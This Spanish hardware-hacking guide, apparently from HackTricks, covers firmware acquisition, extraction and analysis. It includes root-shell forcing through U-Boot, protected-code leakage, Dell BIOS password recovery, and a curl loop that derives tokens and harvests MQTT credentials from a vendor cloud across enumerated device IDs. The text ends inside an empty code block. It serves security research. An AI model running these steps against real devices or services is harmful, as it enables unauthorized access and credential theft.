# <span class="translation-source-anchor" id="firmware-analysis"></span>Análisis de firmware

{{#include ../../banners/hacktricks-training.md}}

Para el paso de descifrado del firmware en una cadena de acceso a servicios DDS/RTPS, consulta [el pivote compuesto UPK de Unitree](../../network-services-pentesting/dds-rtps-security.md#compound-pivots-exposed-by-dds-service-access).

## <span class="translation-source-anchor" id="introduction"></span>**Introducción**

### <span class="translation-source-anchor" id="related-resources"></span>Recursos relacionados

Para adquirir firmware mediante interfaces de hardware expuestas, consulta [Volcado de firmware asistido por consola UART](../hardware-hacking/uart.md#dumping-firmware-with-uart-console) y [Volcado de memoria flash SPI](../hardware-hacking/spi.md#dumping-firmware-from-eeproms). Para obtener una captura UART repetible durante el arranque, antes de acceder a la consola, consulta [Adquisición controlada por SCPI con fuente de alimentación y osciloscopio](../hardware-hacking/uart.md#automating-boot-time-uart-capture-with-scpi).

{{#ref}}
uefi-ifr-nvram-security-setting-patching.md
{{#endref}}

{{#ref}}
synology-encrypted-archive-decryption.md
{{#endref}}

{{#ref}}
../../network-services-pentesting/32100-udp-pentesting-pppp-cs2-p2p-cameras.md
{{#endref}}

{{#ref}}
android-mediatek-secure-boot-bl2_ext-bypass-el3.md
{{#endref}}

{{#ref}}
mediatek-xflash-carbonara-da2-hash-bypass.md
{{#endref}}

El firmware es un software esencial que permite que los dispositivos funcionen correctamente, ya que gestiona y facilita la comunicación entre los componentes de hardware y el software con el que interactúan los usuarios. Se almacena en memoria permanente, lo que garantiza que el dispositivo pueda acceder a instrucciones esenciales desde el momento en que se enciende y, así, iniciar el sistema operativo. Examinar y, posiblemente, modificar el firmware es un paso fundamental para identificar vulnerabilidades de seguridad.<sup>[[2]](#references)[[3]](#references)</sup>

## <span class="translation-source-anchor" id="gathering-information"></span>**Recopilación de información**

La **recopilación de información** es un paso inicial fundamental para comprender la composición de un dispositivo y las tecnologías que utiliza. Este proceso implica recopilar datos sobre:

- La arquitectura de la CPU y el sistema operativo que ejecuta
- Detalles del cargador de arranque
- Diseño del hardware y hojas de datos
- Métricas de la base de código y ubicaciones del código fuente
- Bibliotecas externas y tipos de licencia
- Historial de actualizaciones y certificaciones reglamentarias
- Diagramas de arquitectura y flujo
- Evaluaciones de seguridad y vulnerabilidades identificadas

Para este fin, las herramientas de **inteligencia de fuentes abiertas (OSINT)** son invaluables, al igual que el análisis de cualquier componente de software de código abierto disponible mediante procesos de revisión manuales y automatizados. Herramientas como [Coverity Scan](https://scan.coverity.com) y [LGTM de Semmle](https://lgtm.com/#explore) ofrecen análisis estático gratuito que puede aprovecharse para encontrar posibles problemas.

## <span class="translation-source-anchor" id="acquiring-the-firmware"></span>**Obtención del firmware**

La obtención del firmware puede abordarse de varias maneras, cada una con su propio nivel de complejidad:

- **Directamente** de la fuente (desarrolladores, fabricantes)
- **Compilándolo** siguiendo las instrucciones proporcionadas
- **Descargar** desde sitios oficiales de soporte
- Utilizar consultas **Google dork** para encontrar archivos de firmware alojados
- Acceder directamente al **almacenamiento en la nube** con herramientas como [S3Scanner](https://github.com/sa7mon/S3Scanner)
- Interceptar **actualizaciones** mediante técnicas de intermediario (man-in-the-middle)
- **Extraer** el firmware del dispositivo mediante conexiones como **UART**, [**JTAG**](../hardware-hacking/jtag.md#halting-the-cpu-and-dumping-memoryflash) o **PICit**
- **Rastrear** las solicitudes de actualización en las comunicaciones del dispositivo
- Identificar y utilizar **puntos de conexión de actualización codificados de forma fija**
- **Volcar** el contenido desde el cargador de arranque o la red
- **Retirar y leer** el chip de almacenamiento cuando todo lo demás falla, utilizando las herramientas de hardware adecuadas

### <span class="translation-source-anchor" id="uart-only-logs-force-a-root-shell-via-u-boot-env-in-flash"></span>Registros solo por UART: forzar un shell de root mediante el entorno de U-Boot en la memoria flash

Si se ignora la recepción UART (solo hay registros), aún puedes forzar un shell de init **editando sin conexión el bloque del entorno de U-Boot** :<sup>[[6]](#references)</sup>

1. Volcar la memoria flash SPI con una pinza SOIC-8 y un programador (3,3 V):
   ```bash
   flashrom -p ch341a_spi -r flash.bin
   ```
2. Localiza la partición del entorno de U-Boot, edita `bootargs` para incluir `init=/bin/sh` y **vuelve a calcular el CRC32 del entorno de U-Boot** para el bloque.
3. Vuelve a grabar solo la partición del entorno y reinicia; debería aparecer un shell en UART.

Esto resulta útil en dispositivos integrados cuyo shell del cargador de arranque está desactivado, pero cuya partición del entorno se puede escribir mediante acceso externo a la memoria flash.

### <span class="translation-source-anchor" id="disclosing-protected-code-through-a-firewall-copy-task"></span>Revelación de código protegido mediante una tarea de copia del Firewall

Algunas MCU permiten que el código de aplicación no protegido invoque una puerta de enlace a una región protegida, en lugar de leer directamente la memoria flash protegida. Tras obtener la ejecución de código en la aplicación, inspecciona cada tarea de la puerta de enlace como una primitiva independiente de transferencia de memoria. En el caso de Cypherock X1, la puerta de llamada del Firewall del STM32L4 aceptaba una tarea, un puntero `data` externo, una longitud y una `address` protegida. Una tarea de escritura no rechazaba un puntero de origen `data` que apuntaba al código del Firewall. La persona que llamaba no podía leer ese código directamente, pero la propia puerta de enlace podía copiarlo a un almacenamiento no volátil protegido que una tarea de lectura permitida dejaba ver.<sup>[[15]](#references)</sup>

Para reproducir este tipo de revelación, identifica una página de almacenamiento protegido que se pueda escribir y que tenga una tarea de lectura correspondiente, establece como origen de escritura direcciones sucesivas del código protegido y lee los bytes almacenados temporalmente. Comprueba el medio de almacenamiento antes de repetir las escrituras: en este caso era memoria flash, así que había que borrar una página antes de reutilizarla. Los investigadores utilizaron una rutina que borraba y restauraba el contenido válido de Secure Data Storage y, a continuación, almacenaban temporalmente el código en el espacio libre restante, en lugar de sobrescribir los datos de la cartera. Esto requiere ejecutar código en el MCU y disponer de una puerta de llamada accesible; no es un bypass de lectura directa desde un host no autenticado.<sup>[[15]](#references)</sup>

El código recuperado puede exponer [brechas de confianza en la actualización del firmware y la integridad del arranque](firmware-integrity.md#fragmented-update-state-and-writable-integrity-metadata).<sup>[[15]](#references)</sup>

## <span class="translation-source-anchor" id="analyzing-the-firmware"></span>Análisis del firmware

Ahora que **tienes el firmware**, necesitas extraer información sobre él para saber cómo tratarlo. Algunas herramientas que puedes usar para ello:

```bash
file <bin>
strings -n8 <bin>
strings -tx <bin> #print offsets in hex
hexdump -C -n 512 <bin> > hexdump.out
hexdump -C <bin> | head # might find signatures in header
fdisk -lu <bin> #lists a drives partition and filesystems if multiple
```

Si no encuentras mucho con esas herramientas, comprueba la **entropía** de la imagen con `binwalk -E <bin>`. Si es baja, es poco probable que esté cifrada. Si es alta, probablemente esté cifrada (o comprimida de alguna manera).

Además, puedes usar estas herramientas para extraer **archivos incrustados en el firmware**:


{{#ref}}
../../generic-methodologies-and-resources/basic-forensic-methodology/partitions-file-systems-carving/file-data-carving-recovery-tools.md
{{#endref}}

O [**binvis.io**](https://binvis.io/#/) ([código](https://code.google.com/archive/p/binvis/)) para inspeccionar el archivo.

### <span class="translation-source-anchor" id="raw-display-assets-in-external-flash"></span>Recursos gráficos sin procesar en la memoria flash externa

Un volcado SPI externo no es necesariamente el firmware ejecutable del MCU. Para un objetivo Cortex-M, compara el inicio de cada región de código candidata con el mapa de memoria del dispositivo: una tabla de vectores normal comienza con un puntero de pila SRAM plausible y una dirección del gestor de reinicio en memoria ejecutable. La ausencia de una tabla de vectores en el desplazamiento cero no demuestra por sí sola que todo el chip carezca de código; inspecciona otros desplazamientos y la disposición de arranque. Si `binwalk` no encuentra ningún contenedor, inspecciona los bytes sin procesar y correlaciona las direcciones de lectura de la flash de una [captura SPI decodificada](../hardware-hacking/spi.md#reconstructing-spi-flash-reads-with-a-logic-analyzer) con las acciones que cargan pantallas nuevas.<sup>[[14]](#references)</sup>

Para una región de recursos gráficos de pantalla, prueba formatos de píxel y dimensiones posibles en lugar de dar por sentado que se trata de PNG/JPEG. El dispositivo citado usaba fotogramas **RGB565 little-endian de 80×160** : a dos bytes por píxel, un fotograma ocupa **25.600 bytes** (25 KiB), no 24 kilobits. Una dirección de lectura de la flash decodificada permitió identificar el desplazamiento del recurso gráfico de pantalla; el investigador convirtió una imagen preparada con `ffmpeg -i bubo.jpg -pix_fmt rgb565le test.rgb`, reemplazó en el volcado original el recurso de igual tamaño, la escribió con `flashrom -p linux_spi:dev=/dev/spidev0.0 -w flashme.bin` y confirmó que la nueva imagen aparecía en la pantalla. Esto demuestra que se pueden escribir *recursos gráficos externos de pantalla*, no que se haya extraído o regrabado el firmware interno del MCU. Conserva el volcado original y verifica las dimensiones, el orden de bytes, el desplazamiento y la longitud del reemplazo antes de escribir.<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="differential-flash-analysis-and-recoverable-xor-secret-stores"></span>Análisis diferencial de la flash y almacenes de secretos XOR recuperables

Cuando un ajuste del firmware no tiene un formato de almacenamiento documentado, primero realiza varias lecturas de la flash en las mismas condiciones, cambia **exactamente un** ajuste, vuelve a volcar el chip completo y compara los desplazamientos. Repetir el experimento con valores controlados permite distinguir el ajuste de los contadores y los metadatos de escritura; los cambios en nuevos desplazamientos, en vez de sobrescribir los datos en el mismo lugar, indican un almacén de solo anexado o estructurado como un registro. Conserva las entradas eliminadas o marcadas como eliminadas, porque sus bytes de carga útil podrían seguir siendo recuperables.<sup>[[12]](#references)[[13]](#references)</sup>

```bash
sha256sum baseline-1.bin baseline-2.bin baseline-3.bin
cmp -l baseline-1.bin changed.bin
```

Una vez localizada la región, extrae los módulos del firmware con herramientas como `binwalk` y aplica ingeniería inversa en Ghidra al código de escritura y validación. Confirma en el código los límites de los campos, el relleno, la indexación de claves y la derivación de claves, en lugar de inferir el esquema solo a partir de patrones del texto cifrado.<sup>[[12]](#references)</sup>

#### <span class="translation-source-anchor" id="recover-keys-from-encrypted-zero-padding"></span>Recuperar claves a partir del relleno cero cifrado

Como se describe en [el cifrado basado en XOR](../../crypto/symmetric/#xor-based-encryption), el texto en claro conocido revela bytes del flujo de claves en los mismos desplazamientos. Un campo de tamaño fijo queda especialmente expuesto cuando su relleno con ceros abarca todos los índices de una clave XOR repetitiva: el relleno cifrado revela directamente esos bytes de la clave, porque `0x00 XOR key_byte = key_byte`. Si se cubren todos los índices de la clave, reconstruye la clave a partir del final del texto cifrado y descifra los bytes con contenido.<sup>[[12]](#references)</sup>

El formato vulnerable de contraseña de BIOS DVAR de Dell es un ejemplo concreto: el byte `0` de un campo de 32 bytes está en texto claro, mientras que los bytes `1..31` usan una clave repetitiva de 20 bytes.<sup>[[12]](#references)</sup>

```text
stored[0] = password[0]
stored[i] = password[i] XOR key[(i - 1) mod 20]  # i = 1..31
```

Para una longitud de contraseña `L`, las posiciones `L..31` eran ceros antes de aplicar XOR. Cuando `L <= 12`, esas posiciones cubren todos los índices de la clave, por lo que se recuperan la clave completa y la contraseña sin fuerza bruta:<sup>[[12]](#references)</sup>

```text
key[(i - 1) mod 20] = stored[i]                  # padding positions
password[i] = stored[i] XOR key[(i - 1) mod 20] # populated positions
```

#### <span class="translation-source-anchor" id="lift-keys-from-historical-records"></span>Extraer claves de registros históricos

No analices cada registro de forma independiente. La clave DVAR se deriva aproximadamente como `modified_md5(device_seed || variable_GUID || password[0])`: la semilla del dispositivo y el GUID son fijos, y la única entrada que depende de la contraseña es su primer byte en claro. Esto da como máximo 256 claves por dispositivo y hace que los registros que comienzan con el mismo byte compartan una clave. Agrupa los registros activos y eliminados según ese byte; un registro histórico corto puede filtrar la clave completa mediante el relleno y descifrar un registro actual más largo cuyo propio relleno no basta. Por tanto, la rotación de contraseñas puede aumentar la exposición cuando el texto cifrado antiguo se marca como eliminado en lugar de borrarse.<sup>[[12]](#references)</sup>

La herramienta [`dellpwn`](https://github.com/R3n5k1/dellpwn) localiza DVAR, valida los registros candidatos, recupera las contraseñas y puede mostrar los bytes sin procesar almacenados/de la clave. Compílala desde una copia del repositorio y analiza una imagen flash verificada de la siguiente manera:<sup>[[13]](#references)</sup>

```bash
cargo install --path .
dellpwn scan dump.bin --raw
dellpwn scan dump.bin --partial  # include uncertain recoveries
```

En analizadores personalizados, descarta los falsos positivos usando la estructura de los registros, restricciones sobre caracteres imprimibles, comprobaciones del relleno con ceros, entropía de la clave y coherencia cuando la clave se repite. Si los volcados repetidos muestran cambios de bits dispersos por escritura, enumera las máscaras observadas y clasifica las correcciones con estas restricciones, pero indica los caracteres ambiguos en lugar de presentar un resultado heurístico como una recuperación exacta.<sup>[[12]](#references)</sup>

Los verificadores de contraseñas deberían almacenar un hash unidireccional con sal e iteraciones, en lugar de texto cifrado reversible, y los almacenes con estructura de registro deberían eliminar de forma segura el material secreto reemplazado.<sup>[[12]](#references)</sup>

### <span class="translation-source-anchor" id="getting-the-filesystem"></span>Obtener el sistema de archivos

Con las herramientas comentadas anteriormente, como `binwalk -ev <bin>`, deberías haber podido **extraer el sistema de archivos**.\
Binwalk suele extraerlo dentro de una **carpeta con el nombre del tipo de sistema de archivos**, que normalmente es uno de los siguientes: squashfs, ubifs, romfs, rootfs, jffs2, yaffs2, cramfs, initramfs.

#### <span class="translation-source-anchor" id="manual-filesystem-extraction"></span>Extracción manual del sistema de archivos

A veces, binwalk **no tiene el byte mágico del sistema de archivos en sus firmas**. En estos casos, usa binwalk para **encontrar el desplazamiento del sistema de archivos y extraer del binario el sistema de archivos comprimido** , y **extrae manualmente** el sistema de archivos según su tipo siguiendo los pasos que se indican a continuación.

```
$ binwalk DIR850L_REVB.bin

DECIMAL HEXADECIMAL DESCRIPTION
----------------------------------------------------------------------------- ---

0 0x0 DLOB firmware header, boot partition: """"dev=/dev/mtdblock/1""""
10380 0x288C LZMA compressed data, properties: 0x5D, dictionary size: 8388608 bytes, uncompressed size: 5213748 bytes
1704052 0x1A0074 PackImg section delimiter tag, little endian size: 32256 bytes; big endian size: 8257536 bytes
1704084 0x1A0094 Squashfs filesystem, little endian, version 4.0, compression:lzma, size: 8256900 bytes, 2688 inodes, blocksize: 131072 bytes, created: 2016-07-12 02:28:41
```

Ejecuta el siguiente **comando dd** para extraer el sistema de archivos Squashfs.

```
$ dd if=DIR850L_REVB.bin bs=1 skip=1704084 of=dir.squashfs

8257536+0 records in

8257536+0 records out

8257536 bytes (8.3 MB, 7.9 MiB) copied, 12.5777 s, 657 kB/s
```

Como alternativa, también puedes ejecutar el siguiente comando.

`$ dd if=DIR850L_REVB.bin bs=1 skip=$((0x1A0094)) of=dir.squashfs`

- Para squashfs (usado en el ejemplo anterior)

`$ unsquashfs dir.squashfs`

Los archivos estarán en el directorio «`squashfs-root`» después.

- Archivos de archivo CPIO

`$ cpio -ivd --no-absolute-filenames -F <bin>`

- Para sistemas de archivos jffs2

`$ jefferson rootfsfile.jffs2`

- Para sistemas de archivos ubifs con memoria flash NAND

`$ ubireader_extract_images -u UBI -s <start_offset> <bin>`

`$ ubidump.py <bin>`

### <span class="translation-source-anchor" id="repacking-a-squashfs-rootfs-inside-a-raw-flash-image"></span>Reempaquetar un rootfs SquashFS dentro de una imagen flash sin procesar

Para modificar un sistema de archivos raíz SquashFS en un volcado flash sin procesar, obtén el inicio y la longitud de la partición de la tabla de particiones del dispositivo y extrae únicamente esa región. En el volcado documentado de 128 MiB del Contra Pocket Player, el rootfs comienza en el LBA 32768 y ocupa 133120 sectores de 512 bytes (65 MiB). Reconstrúyelo con la compresión gzip original y un tamaño de bloque de 131072 bytes. Comprueba que el resultado quepa en la partición antes de escribirlo en una copia del volcado completo. La escritura final con RockUSB depende del dispositivo; este flujo de trabajo no elude las comprobaciones de firma del firmware en otros dispositivos.<sup>[[20]](#references)</sup>

```bash
dd if=nand_dump.bin of=rootfs.squashfs bs=512 skip=32768 count=133120
unsquashfs -d rootfs/ rootfs.squashfs
# Edit the extracted rootfs, then rebuild it.
mksquashfs rootfs/ rootfs_new.squashfs -comp gzip -b 131072 -noappend -no-xattrs
test "$(stat -c%s rootfs_new.squashfs)" -le 68157440 || exit 1
cp nand_dump.bin nand_modded.bin
dd if=rootfs_new.squashfs of=nand_modded.bin bs=512 seek=32768 conv=notrunc
sudo rkflashtool w 0 262144 < nand_modded.bin
```

Usa un sistema de archivos que distinga mayúsculas de minúsculas para extraer y reempaquetar. Este rootfs contiene enlaces simbólicos tanto a `libMali.so` como a `libmali.so`. En un volumen de macOS que no distingue mayúsculas de minúsculas, `unsquashfs` no puede crear ambos; la ausencia de uno de los enlaces puede impedir que RetroArch se inicie después de volver a flashear. Comprueba que ambos enlaces hayan sobrevivido a la extracción antes de reconstruir la imagen.<sup>[[20]](#references)</sup>

Para interpretar la tabla de particiones, consulta [GPT](../../generic-methodologies-and-resources/basic-forensic-methodology/partitions-file-systems-carving/#gpt-guid-partition-table). Para obtener contexto sobre la verificación de firmas, consulta [Integridad del firmware](firmware-integrity.md).

### <span class="translation-source-anchor" id="reconstructing-split-embedded-root-filesystems"></span>Reconstrucción de sistemas de archivos raíz integrados divididos

Si un volcado sin procesar de eMMC/SSD contiene un encabezado de sistema de archivos válido, pero sus desplazamientos de metadatos se extienden más allá de la partición nominal, no lo clasifique inmediatamente como dañado. El código de arranque integrado puede ensamblar el dispositivo raíz real a partir de varios rangos físicos con Device Mapper, por lo que extraer una sola partición GPT solo produce el primer segmento.<sup>[[9]](#references)</sup>

#### <span class="translation-source-anchor" id="triage-the-complete-media-image"></span>Evaluar la imagen completa del medio

Primero, verifique que la adquisición haya finalizado, que el tamaño sea estable y que ningún proceso siga teniendo abierta la imagen para escritura. Si el nombre del archivo codifica una dirección inicial y final, compare ese rango con el número real de bytes. Recupere la GPT en modo de solo lectura y conecte únicamente el rango necesario; **no** ejecute `vgchange -ay` en un volumen físico no confiable desde la estación de trabajo, ya que pueden producirse colisiones entre grupos de volúmenes y escrituras involuntarias.<sup>[[9]](#references)</sup>

```bash
stat -c '%s bytes' firmware.bin
lsof -- firmware.bin
fdisk -l firmware.bin
parted firmware.bin unit B print

# Inspect one partition without copying it
sudo losetup --find --show --read-only \
  --offset "$PART_OFF" --sizelimit "$PART_LEN" firmware.bin
```

Prefiera una máquina virtual desechable cuando la lógica de inicialización original o una pila LVM necesite acceder a la imagen completa. Los registros históricos de arranque de una partición de arranque estándar son especialmente útiles: es posible que el cargador de arranque haya registrado desplazamientos del contenedor propietario, longitudes de componentes, selección de ranura, reglas de alineación y verificación de firmas. Use esos valores para extraer una línea de comandos, un kernel o un initramfs integrados; luego valide cada archivo resultante por separado con `file`, bytes mágicos y `binwalk`; leer hasta el final del contenedor puede añadir accidentalmente al kernel un initrd, un objeto ACPI, o una firma.<sup>[[9]](#references)</sup>

#### <span class="translation-source-anchor" id="recover-the-boot-time-block-map"></span>Recuperar el mapa de bloques durante el arranque

Extraiga el initramfs del kernel y analice mediante ingeniería inversa su `/init` y las bibliotecas de almacenamiento que utilice. En [Herramientas de ingeniería inversa y métodos básicos](../../reversing/reversing-tools-basic-methods/), siga las referencias a cadenas de `/proc/cmdline`, `/dev/mapper/`, `dmsetup`, `BLKGETSIZE64` y las rutas de las particiones; después, rastree el código que selecciona la ranura A/B activa y construye la tabla. Algunos puntos de partida útiles en radare2 son `r2 -A init`, `afl`, `pdf @ main` y `pdf @ fcn.xxxxx`.<sup>[[9]](#references)</sup>

El destino linear asigna rangos consecutivos de un dispositivo virtual a rangos de uno o más dispositivos subyacentes. Una tabla recuperada de dos segmentos suele tener esta forma (todas las posiciones y longitudes se expresan en sectores de 512 bytes):<sup>[[9]](#references)[[10]](#references)</sup>

```text
0              <seg1_sectors> linear /dev/mmcblk0p2 0
<seg1_sectors> <seg2_sectors> linear /dev/mmcblk0p4 <tail_start>
```

Reproduzca exactamente los cálculos aritméticos del código máquina, incluidos el ancho de los enteros, los desplazamientos de bits y las conversiones de unidades. Por ejemplo, la siguiente expresión redondea por defecto un tamaño en bytes al límite de 4 KiB y solo entonces lo convierte a sectores de 512 bytes; reemplazarla por `p4_bytes // 512` desplaza el extremo seleccionado en `p4_bytes % 4096` siempre que la partición no esté alineada a página.<sup>[[9]](#references)</sup>

```python
p4_sectors = (p4_bytes >> 12) << 3
effective_bytes = p4_sectors * 512
tail_start = effective_bytes - tail_distance
```

Reconstruya una imagen plana para el análisis copiando los rangos en el orden de la tabla con bloques de tamaño limitado, en lugar de cargar en memoria el volcado completo del medio. Esto también evita crear dispositivos de mapeo en el sistema anfitrión. Mantenga como comprobaciones independientes los desplazamientos derivados de la GPT, los recuentos de sectores invertidos y la longitud resultante del archivo.<sup>[[9]](#references)</sup>

#### <span class="translation-source-anchor" id="distinguish-corruption-from-a-constant-reconstruction-error"></span>Distinguir la corrupción de un error constante de reconstrucción

En SquashFS, compruebe la firma `hsqs` y decodifique el campo de 64 bits `bytes_used` en formato little-endian, ubicado en el desplazamiento 40 del superbloque, antes de ejecutar `unsquashfs`. Si la extracción falla en varias estructuras no relacionadas, busque en una amplia ventana alrededor de las posiciones esperadas y exija candidatos con sólidas características estructurales: un bloque de metadatos descomprimible, varias entradas de directorio consecutivas válidas, campos de inodo plausibles, un inodo raíz coherente con el recuento de inodos o una estructura válida de metadatos de integridad. Una única coincidencia mágica no es suficiente.<sup>[[9]](#references)</sup>

```python
import struct

with open("rootfs.img", "rb") as f:
    sb = f.read(96)
assert sb[:4] == b"hsqs"
bytes_used = struct.unpack_from("<Q", sb, 40)[0]
nominal_end = (bytes_used + 4095) & ~4095
print(hex(bytes_used), hex(nominal_end))
```

Cuando el mismo delta con signo hace válidas estructuras independientes —por ejemplo, los metadatos de directorio y un registro verity—, la causa probable es un error sistemático en el inicio del segmento, no la falta de bytes. Vuelve a la aritmética invertida y busca restos descartados, problemas de signo, desbordamientos o redondeos a sectores/páginas antes de intentar recuperar archivos huérfanos o modificar los metadatos del sistema de archivos.<sup>[[9]](#references)</sup>

Por último, mantén separadas las fronteras de protección: los volúmenes LUKS sellados por TPM protegen la confidencialidad de los datos, mientras que una asignación dm-verity firmada protege la integridad del sistema de archivos raíz. Un TPM de software no recupera una clave sellada al TPM físico original, y arrancar un SquashFS modificado mediante un init solo para investigación que omite la verificación verity no falsifica su firma ni vulnera dm-verity.<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="analyzing-firmware"></span>Análisis del firmware

Una vez obtenido el firmware, es esencial diseccionarlo para comprender su estructura y sus posibles vulnerabilidades. Este proceso implica utilizar diversas herramientas para analizar y extraer datos valiosos de la imagen del firmware.

### <span class="translation-source-anchor" id="initial-analysis-tools"></span>Herramientas de análisis inicial

Para consultar más herramientas y lecturas sobre análisis de firmware, visita la [sección de firmware de Herramientas y recursos de terceros](../../generic-methodologies-and-resources/third-party-tools-and-resources.md#firmware).

Se proporciona un conjunto de comandos para la inspección inicial del archivo binario (denominado `<bin>`). Estos comandos ayudan a identificar tipos de archivo, extraer cadenas, analizar datos binarios y comprender los detalles de las particiones y del sistema de archivos:

```bash
file <bin>
strings -n8 <bin>
strings -tx <bin> #prints offsets in hexadecimal
hexdump -C -n 512 <bin> > hexdump.out
hexdump -C <bin> | head #useful for finding signatures in the header
fdisk -lu <bin> #lists partitions and filesystems, if there are multiple
```

Para evaluar el estado de cifrado de la imagen, se comprueba la **entropía** con `binwalk -E <bin>`. Una entropía baja sugiere que no hay cifrado, mientras que una entropía alta indica un posible cifrado o compresión.

Para extraer **archivos incrustados**, se recomiendan herramientas y recursos como la documentación de **file-data-carving-recovery-tools** y **binvis.io** para inspeccionar archivos.

### <span class="translation-source-anchor" id="extracting-the-filesystem"></span>Extracción del sistema de archivos

Con `binwalk -ev <bin>`, normalmente se puede extraer el sistema de archivos, a menudo en un directorio cuyo nombre corresponde al tipo de sistema de archivos (p. ej., squashfs, ubifs). Sin embargo, cuando **binwalk** no reconoce el tipo de sistema de archivos porque faltan los bytes mágicos, es necesario extraerlo manualmente. Esto implica utilizar `binwalk` para localizar el desplazamiento del sistema de archivos y, después, el comando `dd` para extraerlo:

```bash
$ binwalk DIR850L_REVB.bin

$ dd if=DIR850L_REVB.bin bs=1 skip=1704084 of=dir.squashfs
```

A continuación, según el tipo de sistema de archivos (p. ej., squashfs, cpio, jffs2, ubifs), se utilizan distintos comandos para extraer manualmente su contenido.

### <span class="translation-source-anchor" id="filesystem-analysis"></span>Análisis del sistema de archivos

Una vez extraído el sistema de archivos, comienza la búsqueda de fallos de seguridad. Se presta atención a los demonios de red inseguros, las credenciales codificadas, los puntos de conexión de la API, las funciones del servidor de actualizaciones, el código sin compilar, los scripts de inicio y los binarios compilados para analizarlos sin conexión.

Entre las **ubicaciones clave** y los **elementos** que conviene inspeccionar se incluyen:

- **etc/shadow** y **etc/passwd** para las credenciales de usuario
- Certificados y claves SSL en **etc/ssl**
- Archivos de configuración y scripts en busca de posibles vulnerabilidades
- Binarios incrustados para un análisis más detallado
- Servidores web y binarios comunes de dispositivos IoT

Varias herramientas ayudan a descubrir información confidencial y vulnerabilidades en el sistema de archivos:

- [**LinPEAS**](https://github.com/carlospolop/PEASS-ng) y [**Firmwalker**](https://github.com/craigz28/firmwalker) para buscar información confidencial
- [**The Firmware Analysis and Comparison Tool (FACT)**](https://github.com/fkie-cad/FACT_core) para realizar un análisis exhaustivo del firmware
- [**FwAnalyzer**](https://github.com/cruise-automation/fwanalyzer), [**ByteSweep**](https://gitlab.com/bytesweep/bytesweep), [**ByteSweep-go**](https://gitlab.com/bytesweep/bytesweep-go), y [**EMBA**](https://github.com/e-m-b-a/emba) para análisis estáticos y dinámicos

### <span class="translation-source-anchor" id="security-checks-on-compiled-binaries"></span>Comprobaciones de seguridad en binarios compilados

Es necesario examinar en busca de vulnerabilidades tanto el código fuente como los binarios compilados que se encuentren en el sistema de archivos. Herramientas como **checksec.sh** para binarios de Unix y **PESecurity** para binarios de Windows ayudan a identificar binarios desprotegidos que podrían ser vulnerables a ataques.

## <span class="translation-source-anchor" id="harvesting-cloud-config-and-mqtt-credentials-via-derived-url-tokens"></span>Obtención de credenciales de configuración en la nube y de MQTT mediante tokens de URL derivados

Muchos concentradores de IoT obtienen la configuración específica de cada dispositivo de un endpoint en la nube con un formato similar a:<sup>[[5]](#references)</sup>

- `https://<api-host>/pf/<deviceId>/<token>`

Durante el análisis del firmware, puede descubrirse que `<token>` se deriva localmente del ID del dispositivo mediante un secreto codificado, por ejemplo:

- token = MD5( deviceId || STATIC_KEY ) y se representa en hexadecimal en mayúsculas

Este diseño permite que cualquier persona que conozca el deviceId y el STATIC_KEY reconstruya la URL y obtenga la configuración de la nube, que a menudo revela credenciales MQTT en texto sin cifrar y prefijos de temas.

Flujo de trabajo práctico:

1) Extraer deviceId de los registros de arranque de UART

- Conecte un adaptador UART de 3,3 V (TX/RX/GND) y capture los registros:

```bash
picocom -b 115200 /dev/ttyUSB0
```

- Busque líneas que muestren el patrón de URL de configuración en la nube y la dirección del broker, por ejemplo:

```
Online Config URL https://api.vendor.tld/pf/<deviceId>/<token>
MQTT: mqtt://mq-gw.vendor.tld:8001
```

2) Recuperar STATIC_KEY y el algoritmo del token del firmware

- Cargue los binarios en Ghidra/radare2 y busque la ruta de configuración ("/pf/") o el uso de MD5.
- Confirme el algoritmo (p. ej., MD5(deviceId||STATIC_KEY)).
- Derive el token en Bash y convierta el resumen a mayúsculas:

```bash
DEVICE_ID="d88b00112233"
STATIC_KEY="cf50deadbeefcafebabe"
printf "%s" "${DEVICE_ID}${STATIC_KEY}" | md5sum | awk '{print toupper($1)}'
```

3) Obtener la configuración de la nube y las credenciales MQTT

- Construya la URL y obtenga el JSON con curl; analícelo con jq para extraer los secretos:

```bash
API_HOST="https://api.vendor.tld"
TOKEN=$(printf "%s" "${DEVICE_ID}${STATIC_KEY}" | md5sum | awk '{print toupper($1)}')
curl -sS "$API_HOST/pf/${DEVICE_ID}/${TOKEN}" | jq .
# Fields often include: mqtt host/port, clientId, username, password, topic prefix (tpkfix)
```

4) Aprovechar MQTT en texto sin cifrar y ACL de temas débiles (si existen)

- Usa las credenciales recuperadas para suscribirte a temas de mantenimiento y buscar eventos sensibles:

```bash
mosquitto_sub -h <broker> -p <port> -V mqttv311 \
  -i <client_id> -u <username> -P <password> \
  -t "<topic_prefix>/<deviceId>/admin" -v
```

5) Enumera identificadores de dispositivo predecibles (a gran escala y con autorización)

- Muchos ecosistemas incorporan bytes OUI del proveedor, del producto y del tipo, seguidos de un sufijo secuencial.
- Puedes iterar por los identificadores candidatos, generar tokens y obtener configuraciones mediante programación:

```bash
API_HOST="https://api.vendor.tld"; STATIC_KEY="cf50deadbeef"; PREFIX="d88b1603" # OUI+type
for SUF in $(seq -w 000000 0000FF); do
  DEVICE_ID="${PREFIX}${SUF}"
  TOKEN=$(printf "%s" "${DEVICE_ID}${STATIC_KEY}" | md5sum | awk '{print toupper($1)}')
  curl -fsS "$API_HOST/pf/${DEVICE_ID}/${TOKEN}" | jq -r '.mqtt.username,.mqtt.password' | sed "/null/d" && echo "$DEVICE_ID"
done
```

Notas
- Obtén siempre autorización explícita antes de intentar una enumeración masiva.
- Siempre que sea posible, prefiere la emulación o el análisis estático para recuperar secretos sin modificar el hardware objetivo.


El proceso de emular firmware permite realizar un **análisis dinámico** del funcionamiento de un dispositivo o de un programa concreto. Este enfoque puede presentar dificultades debido a dependencias del hardware o de la arquitectura, pero transferir el sistema de archivos raíz o binarios específicos a un dispositivo con la misma arquitectura y el mismo orden de bytes, como una Raspberry Pi, o a una máquina virtual preconfigurada, puede facilitar las pruebas posteriores.

### <span class="translation-source-anchor" id="emulating-individual-binaries"></span>Emulación de binarios individuales

Para examinar programas individuales, es fundamental identificar el orden de bytes y la arquitectura de la CPU del programa.

#### <span class="translation-source-anchor" id="example-with-mips-architecture"></span>Ejemplo con arquitectura MIPS

Para emular un binario con arquitectura MIPS, se puede usar el comando:

```bash
file ./squashfs-root/bin/busybox
```

Y para instalar las herramientas de emulación necesarias:

```bash
